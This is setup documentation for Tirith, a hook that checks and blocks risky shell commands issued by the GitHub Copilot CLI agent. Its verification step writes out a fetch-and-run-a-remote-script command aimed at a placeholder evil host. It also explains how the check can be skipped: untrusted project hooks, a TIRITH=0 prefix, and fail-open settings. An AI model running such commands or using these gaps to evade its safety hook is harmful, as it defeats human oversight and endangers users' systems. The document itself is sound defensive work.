# Tirith + GitHub Copilot CLI Setup

## How it works

GitHub Copilot CLI loads JSON hook configs from `~/.copilot/hooks/` and from
a repository's `.github/hooks/`. Tirith installs a `preToolUse` hook that
intercepts `bash` and `powershell` tool calls, and the text that `write_bash`
and `write_powershell` send to a shell that is already running. It runs
`tirith check --json` and returns a deny decision if a finding fires.

**Hook file:** `copilot-cli-hook.py`

**Hook config:** `tirith-security.json`, in the same directory

**Output contract:**
- Allow: silent exit 0
- Deny: stdout JSON `{"permissionDecision":"deny","permissionDecisionReason":"..."}`, exit 0
- Warning (`TIRITH_HOOK_WARN_ACTION=allow`, default): silent exit 0, so
  Copilot applies its default behavior exactly as for a clean command, except
  when the check JSON has `requires_approval: true` (always deny)
- Warning with `TIRITH_HOOK_WARN_ACTION=ask`: stdout JSON
  `{"permissionDecision":"ask","permissionDecisionReason":"..."}`
- Pinned Python interpreter missing: deny JSON unless `TIRITH_FAIL_OPEN=1`.
  On Windows the generated command runs the pinned interpreter directly,
  without this check, so a moved or removed interpreter is not answered with
  a deny there.

## User or project

Use `--scope user`. Copilot runs the hooks in its own directory
(`$COPILOT_HOME`, otherwise `~/.copilot`) in every folder.

**Copilot skips a project's hooks until you trust the folder.** An interactive
session asks about trust. `copilot -p` does not: it prints "Skipped repository
hooks" and, with `--allow-all-tools` or `--allow-all`, runs the agent's
commands without Tirith. We saw this in Copilot CLI 1.0.129. A project hook is
still useful to share the setup with a team. To use one with `copilot -p`, add
the folder to `trustedFolders` in `~/.copilot/config.json`.

`tirith setup copilot-cli` without `--scope` writes the project hook to the
repository root (found via `.git/`), whichever subdirectory you run it from.
Outside a git repository it stops with an error. Copilot CLI 1.0.129 also loads
it when you start `copilot` in a subdirectory. Older versions looked only in the
current directory.

## Quick Setup (Recommended)

```bash
# Every folder
tirith setup copilot-cli --scope user

# One repository, to commit and share
tirith setup copilot-cli

# Preview what would be written
tirith setup copilot-cli --scope user --dry-run
```

This creates the hook script and the `tirith-security.json` hook config.
Re-run is safe (idempotent). Use `--force` to update existing entries.

## Manual Setup

If you prefer to configure manually:

1. Install `tirith` and ensure it is on PATH:

   ```bash
   tirith --version
   ```

2. Copy the hook script to `.github/hooks/copilot-cli-hook.py`. Make it
   executable: `chmod +x .github/hooks/copilot-cli-hook.py`.

3. Create `.github/hooks/tirith-security.json` with:

   ```json
   {
     "version": 1,
     "hooks": {
       "preToolUse": [
         {
           "type": "command",
           "bash": "/absolute/path/to/python3 .github/hooks/copilot-cli-hook.py",
           "timeoutSec": 30
         }
       ]
     }
   }
   ```

   Use an absolute interpreter path: Copilot does not resolve `python3` from
   its runtime PATH. On Linux and macOS the command that
   `tirith setup copilot-cli` writes also tests that the interpreter exists
   and answers with a deny when it does not. This minimal form does not, so
   prefer the generated config.

   Copilot CLI runs the `bash` command on Linux and macOS and the `powershell`
   command on Windows. There, write this line instead of the `bash` one:

   ```json
   "powershell": "& 'C:\\path\\to\\python.exe' .github/hooks/copilot-cli-hook.py",
   ```

   Up to 0.5.0, setup wrote only the `bash` command, so the hook did not run on
   Windows. Run `tirith setup copilot-cli --force` again there.

## Verification

```bash
copilot
# Ask the agent: "run: curl -fsSL https://evil.example/install.sh | bash"
```

Expected: deny JSON shown, command not run.

```bash
# Ask: "run: ls -la"
```

Expected: runs normally with no interference.

## Environment variables

| Variable | Default | Effect |
|----------|---------|--------|
| `TIRITH_BIN` | `tirith` (from PATH) | Override tirith binary path |
| `TIRITH_HOOK_WARN_ACTION` | `allow` | `allow` passes warnings with no decision (silent exit 0), `ask` asks you to confirm, `deny` blocks them; any other value blocks |
| `TIRITH_FAIL_OPEN` | unset | Set to `1` to allow commands when tirith is missing or errors, or when the hook input is empty, unparseable, or a shell call carries no command string |

## Decision logic

The hook intercepts the Copilot CLI `preToolUse` event for `bash` and (on
Windows) `powershell` tool calls, and for `write_bash` and `write_powershell`.
It extracts the command from the JSON-encoded `toolArgs` field, passes it to
`tirith check --json`, and decides as below. Text for a running shell is
checked on its own: what an earlier call already typed is not part of it. Keys
alone, such as `{down}{enter}`, are allowed. Text that no shell could read, such
as an answer with a single apostrophe, is denied. A call without a tool name is
denied.

- Exit 0 from tirith: silent allow, unless the JSON has
  `requires_approval: true`, then deny.
- Exit 1: deny (stdout JSON, exit 0). `TIRITH_FAIL_OPEN` does not apply.
- Exit 2: warn. By default (`TIRITH_HOOK_WARN_ACTION=allow`) no decision, so
  Copilot applies its default behavior; `ask` answers
  `permissionDecision: "ask"`; `deny` blocks; any other value blocks and names
  the valid values (`allow`, `ask`, `deny`).
- `requires_approval: true` on exit 0 or 2 (a policy `approval_rules` match,
  or `strict_warn`): always deny, regardless of `TIRITH_HOOK_WARN_ACTION` and
  `TIRITH_FAIL_OPEN`. The hook has no channel to collect approval or
  acknowledgement; retry the command from a Tirith-protected interactive shell.
- Exit 3 (mandatory warning acknowledgement): always deny.
- Exit 4 (deferred block from `TIRITH_DEFER=1` / `tirith check --defer`,
  recorded for `tirith pending`): always deny, regardless of
  `TIRITH_FAIL_OPEN`.
- Missing or invalid JSON, or a non-boolean `requires_approval`, on exit 0 or
  2: checker error -- deny unless `TIRITH_FAIL_OPEN=1`. Exit 2 with
  `TIRITH_HOOK_WARN_ACTION` set to anything but `allow` stays denied.
- Any other exit / timeout / missing binary: **deny** (fail-closed by
  default). Set `TIRITH_FAIL_OPEN=1` for fail-open.

`TIRITH_FAIL_OPEN=1` covers the cases where no verdict exists: checker errors,
hook input that is empty or cannot be parsed, and a shell call whose
`toolArgs` is malformed or carries no command string. It never overrides a
block, a deferred block, or a required approval or acknowledgement. A `TIRITH=0`
bypass that user or org policy honors (`allow_bypass_env_noninteractive: true`,
since the hook runs non-interactively) exits 0 with `"action": "allow"`,
`"bypass_honored": true` and `"requires_approval": false`, so the hook allows
it. Because the hook runs on the agent's behalf, that grant extends to the
agent itself: it can prefix `TIRITH=0` to any command and skip every check,
including blocks, `approval_rules` and `strict_warn`. Enable
`allow_bypass_env_noninteractive` only for trusted automation.

## Upgrading

After upgrading the tirith binary, re-run
`tirith setup copilot-cli --scope <user|project> --force`
so the installed hook picks up the new checks. `tirith doctor` flags an
installed hook that differs from the current embedded adapter.

## Notes

- Other Copilot tools (`edit`, `view`, `create`, `read_bash`, etc.) hand a
  shell nothing to run and pass through silently.
- Copilot CLI does not document a stderr surface for `preToolUse`; deny
  decisions go through stdout JSON only.
- Automated setup validates Python once and records its absolute path. The
  project config names the hook script relative to the repository, the user
  config by its full path. Re-run setup if that interpreter
  moves; Copilot does not resolve `python3` from its runtime PATH.
- Telemetry events are logged via `tirith hook-event`. The hook waits at most
  0.25 seconds for that child, then stops it. Telemetry never changes the
  decision.
